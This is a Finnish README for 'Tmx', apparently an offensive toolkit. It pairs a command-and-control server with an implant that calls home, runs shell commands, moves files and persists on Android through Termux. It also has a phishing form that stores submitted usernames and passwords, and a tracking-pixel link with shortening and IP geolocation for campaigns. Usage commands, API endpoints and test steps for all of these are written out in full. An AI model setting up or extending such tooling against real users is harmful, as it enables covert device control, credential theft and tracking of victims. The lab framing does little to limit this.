# Tmx

Kaksiosainen etähallintakehys laboratorioon: palvelin (C2) ja agentti (implantti),
joka soittaa palvelimelle päin. Mukana on myös lomakesivu, jonka lähetykset
kirjautuvat samaan kantaan.

```
   [ operaattori ] --selain--> c2_server.py  <--long-poll-- implant.py
                                     |                    (Termux / Linux)
                                     +-- tmx.db, received/
                                     +-- phish-sivu (erillinen portti)
```

Kaikki liikenne lähtee implantilta ulospäin; implantti ei avaa portteja eikä
kuuntele mitään. Palvelin ei koskaan yhdistä implanttiin.

| Tiedosto | Tehtävä |
| --- | --- |
| `run.sh` | Yksi tiedosto: venv, riippuvuudet, avaimet, valikko |
| `tmx.py` | Valikko ja komentorivi samoihin toimintoihin |
| `c2_server.py` | API, selainkonsoli, SQLite, tiedostonsiirto, phish-sivu |
| `implant.py` | Agentti: pelkkä stdlib, toimii Termuxin pythonilla ilman pip:iä |
| `termux/install.sh` | Asennus Termuxiin (python, wake-lock, boot-skripti) |
| `termux/uninstall.sh` | Pysäytys ja poisto käynnistyksestä |
| `tmx.db`, `received/` | Syntyvät ajossa, eivät versioinnissa |
| `Korjaa.py` | Alkuperäinen yksitiedostoversio, säilytetty sellaisenaan; ei ylläpidossa |

## Yksi tiedosto

```bash
bash run.sh
```

Skripti luo `.venv`in jos sitä ei ole, asentaa `aiohttp`in, generoi
operaattori- ja bootstrap-avaimen ja avaa valikon:

```
 1  käynnistä palvelin              6  seurantalinkki (IP-osuma)
 2  käynnistä implantti             7  osumaloki
 3  istunnot                        8  kalastusloki
 4  lähetä komento                  9  tiedostot
 5  seuraa istuntoa                 0  lopeta
```

Samat toiminnot suoraan:

```bash
export TMX_TOKEN=<operaattoritoken>
.venv/bin/python tmx.py sessions
.venv/bin/python tmx.py send --session <id> --kind shell --arg 'id'
.venv/bin/python tmx.py follow --session <id>
.venv/bin/python tmx.py link --label kampanja --shorten
.venv/bin/python tmx.py hits
```

`TMX_C2`, `TMX_PHISH`, `TMX_TOKEN`, `TMX_BOOTSTRAP` ja `TMX_SHORTENER`
ympäristömuuttujat ohjaavat osoitteet ja avaimet. Lyhennin ohitetaan
automaattisesti, jos osoite on paikallinen — lyhennyspalvelut eivät hyväksy
`127.0.0.1`-linkkejä.

## Palvelin käsin

```bash
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
C2_OPERATOR_TOKEN=... C2_BOOTSTRAP_KEY=... .venv/bin/python c2_server.py
```

Ilman ympäristömuuttujia avaimet generoidaan ja tulostetaan käynnistyksessä.

```
[+] C2        http://127.0.0.1:8080/
[+] Phish     http://127.0.0.1:8081/
[i] C2_OPERATOR_TOKEN=…
[i] C2_BOOTSTRAP_KEY=…
```

Avaa `http://127.0.0.1:8080/`, liitä operaattoritoken kenttään. Vasemmalla
istunnot (vihreä piste = polling käynnissä), oikealla pääte. Komennot:

| Syöte | Toiminto |
| --- | --- |
| `id; uname -a` | shell-komento implantilla |
| `!get /polku/tiedosto` | implantti lähettää tiedoston palvelimelle |
| `!put <file-id> /polku` | palvelimen tiedosto kirjoitetaan implantille |
| `!info` | laitetiedot, levy, uptime |
| `exit` | implantti sammuu |

Tiedostolinkit ilmestyvät tulosteen alle. `kalastusloki` näyttää lomakkeen
lähetykset, `osumaloki` IP-linkin osumat.

### Asetukset

| Muuttuja | Oletus | Merkitys |
| --- | --- | --- |
| `C2_BIND`, `C2_PORT` | `127.0.0.1`, `8080` | API ja konsoli |
| `PHISH_BIND`, `PHISH_PORT` | `127.0.0.1`, `8081` | lomakesivu |
| `C2_OPERATOR_TOKEN` | generoitu | konsolin ja operaattori-API:n avain |
| `C2_BOOTSTRAP_KEY` | generoitu | avain, jolla implantti rekisteröityy |
| `C2_DB`, `C2_FILES` | `tmx.db`, `received` | tietokanta ja vastaanotetut tiedostot |
| `GEO_LOOKUP` | `0` | `1` = rikastaa osumat kaupunki/ASN-tiedoilla |
| `GEO_URL` | `https://ipapi.co/{ip}/json/` | käytettävä geopalvelu |
| `GEO_ALLOW_PRIVATE` | `0` | `1` = hae myös yksityiset osoitteet (labra) |
| `GEO_TTL` | `3600` | geotuloksen välimuistin ikä sekunteina |
| `TRUST_PROXY` | `0` | `1` = asiakkaan IP `X-Forwarded-For`-otsakkeesta |
| `POLL_TIMEOUT` | `25` | long-pollin enimmäiskesto sekunteina |
| `STALE_AFTER` | `90` | kuinka kauan istunto lasketaan eläväksi |

## Implantti

```bash
python implant.py --url http://127.0.0.1:8080 --key <bootstrap> --label oma-puhelin
```

Hyödylliset valitsimet: `--state ~/.tmx/state.json` (säilyttää istunnon
uudelleenkäynnistyksen yli), `--config config.json`, `-v`.

`config.json`:

```json
{"url": "http://10.0.2.2:8080", "bootstrap": "…", "label": "Pixel 7", "poll_wait": 25}
```

Implantti rekisteröityy, kysyy komentoja, suorittaa ne ja lähettää tulokset.
Katkennut yhteys ei kaada sitä: backoff 2 → 60 s, ja 401-vastaus pakottaa
uuden rekisteröinnin. Tilatiedosto kirjoitetaan `0600`.

### Termux

```bash
# laitteella, jonka hallinnan omistat
bash termux/install.sh http://<palvelin>:8080 <bootstrap-key> "oma puhelin"
```

Skripti asentaa `python`- ja `termux-api`-paketit, kirjoittaa
`~/.tmx/{implant.py,config.json}`, luo `~/.termux/boot/tmx-start.sh`
(Termux:Boot) ja käynnistää implantin `termux-wake-lock`in kanssa.
Uudelleenkäynnistyksen jälkeinen automaattikäynnistys vaatii Termux:Boot-
sovelluksen (F-Droid) ja sen kerran avaamisen; lisäksi Termuxilta pitää poistaa
akun optimointi.

```bash
bash termux/uninstall.sh      # pysäytys + pois käynnistyksestä
```

## IP-linkki (osumaloki)

Phish-portissa on erillinen linkki, joka kirjaa käynnin ilman lomaketta:

```bash
curl -s -o /dev/null 'http://127.0.0.1:8081/h?c=kampanja1'      # 1x1 GIF
curl -s 'http://127.0.0.1:8081/h?c=kampanja1&html=1'            # pieni sivu
```

`/p.gif` on sama käsittelijä, jos kuva upotetaan sivulle. Kirjaus sisältää
aikaleiman, IP:n, user-agentin, refererin ja `c`-tunnisteen. `GEO_LOOKUP=1`
lisää kaupungin, maan, operaattorin ja ASN:n; tulos välimuistitetaan
IP-kohtaisesti.

Geo-haku lähettää kävijän IP-osoitteen kolmannelle osapuolelle (oletuksena
ipapi.co). Pidä se pois päältä, jos se ei ole hyväksyttävää. Yksityisiä ja
paikallisia osoitteita ei haeta ilman `GEO_ALLOW_PRIVATE=1`.

## API

Kaikki implantin kutsut: `Authorization: Bearer <session-token>` ja
`?session=<id>`. Operaattorin kutsut: `Authorization: Bearer <operator-token>`.

| Kutsu | Kuka | Tehtävä |
| --- | --- | --- |
| `POST /api/register` | implantti (`X-Bootstrap`) | uusi istunto → `{session, token}` |
| `GET /api/ping` | implantti | tokenin tarkistus |
| `GET /api/poll` | implantti | long-poll: `200` komento, `204` ei mitään |
| `POST /api/result` | implantti | `{cmd_id, status, stdout, stderr, truncated, files}` |
| `POST /api/upload?path=&name=` | implantti | raaka runko → tiedosto talteen |
| `GET /api/file/{id}` | molemmat | tiedoston lataus |
| `GET /api/sessions` | operaattori | istunnot, tila, jonon pituus |
| `POST /api/command` | operaattori | `{session, kind, arg}` → `{id}` |
| `GET /api/results?session=&after=` | operaattori | tulokset id:n jälkeen |
| `GET /api/files?session=` | operaattori | tiedostolista |
| `GET /api/phish` | operaattori | lomakesivun lähetykset |
| `GET /h`, `GET /p.gif` | kuka tahansa | IP-linkin osuma (phish-portti) |
| `GET /api/hits` | operaattori | osumaloki + geo |

Komennot ovat tyyppiä `shell`, `get`, `put`, `info`, `sleep`, `exit`. Jono on
istuntokohtainen ja peräkkäinen: yksi komento kerrallaan per laite, ja
toimitettu komento merkitään `delivered` ennen kuin se lähtee, jotta sama
komento ei aja kahdesti.

## Testaus

```bash
C2_OPERATOR_TOKEN=op C2_BOOTSTRAP_KEY=boot .venv/bin/python c2_server.py &
.venv/bin/python implant.py --url http://127.0.0.1:8080 --key boot --label testi &
SID=$(curl -s -H 'Authorization: Bearer op' localhost:8080/api/sessions \
      | python3 -c 'import json,sys; print(json.load(sys.stdin)[0]["id"])')

curl -s -H 'Authorization: Bearer op' -H 'Content-Type: application/json' \
     -d "{\"session\":\"$SID\",\"kind\":\"shell\",\"arg\":\"id\"}" \
     localhost:8080/api/command
curl -s -H 'Authorization: Bearer op' "localhost:8080/api/results?session=$SID&after=0"

curl -s --data 'username=a@b.c&password=salis' localhost:8081/   # phish
sqlite3 tmx.db 'select ts, ip, username, password from phish'
```

## Rajoitteet

- Implantti on tavallinen käyttäjäprosessi. Ilman rootia se näkee sen, mihin
  Termuxilla on oikeus: oma kotihakemisto, jaetun tallennustilan tiedostot
  (`~/storage`) kun lupa on annettu. Muiden sovellusten data, näppäimistö tai
  työpöytä eivät ole saatavilla.
- `termux-api` (kamera, sijainti, leikepöytä, akku, SMS-lista, kontaktit) toimii
  vain, jos käyttäjä on asentanut Termux:API-sovelluksen ja myöntänyt luvan.
  Android 11+ rajoittaa mm. SMS- ja puhelulokeja.
- Lomakesivu ei asenna mitään. Selain ei voi asentaa APK:ta HTTP-vastauksesta,
  Play Protect estää tuntemattomat asennukset oletuksena, ja Android 13+
  estää sivulatauksesta asennettujen sovellusten lisäasetukset. Lomake
  tallentaa vain sen, mitä käyttäjä siihen kirjoittaa.
- IP-osoite antaa kaupungin tarkkuudella sijainnin (usein 50–500 km pielessä,
  operaattorin solmu), operaattorin ja ASN:n. Ei nimeä, osoitetta, puhelinnumeroa
  eikä pääsyä laitteeseen. Mobiiliverkossa CGNAT jakaa saman osoitteen tuhansille
  käyttäjille, jolloin sijainti on operaattorin yhdyskäytävä.
- Ei TLS:ää eikä salattua tietokantaa. Jos palvelin on muussa kuin omassa
  verkossa, laita eteen TLS-pääte (esim. Caddy tai `cloudflared tunnel`) ja
  pidä `C2_BIND`/`PHISH_BIND` loopbackissa.
- Yksi prosessi, yksi SQLite-tiedosto: sopii labraan, ei tuhansiin laitteisiin.
